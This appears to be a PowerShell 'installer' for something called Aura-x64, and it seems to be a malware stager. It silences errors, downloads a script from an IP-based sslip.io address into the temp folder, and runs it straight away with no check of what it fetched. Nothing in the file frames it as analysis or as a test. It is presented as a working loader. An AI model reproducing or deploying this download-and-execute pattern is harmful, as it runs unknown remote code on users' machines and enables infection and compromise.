# Aura-x64 installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Aura-x64 loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Aura-x64.ps1' -OutFile $p
& $p
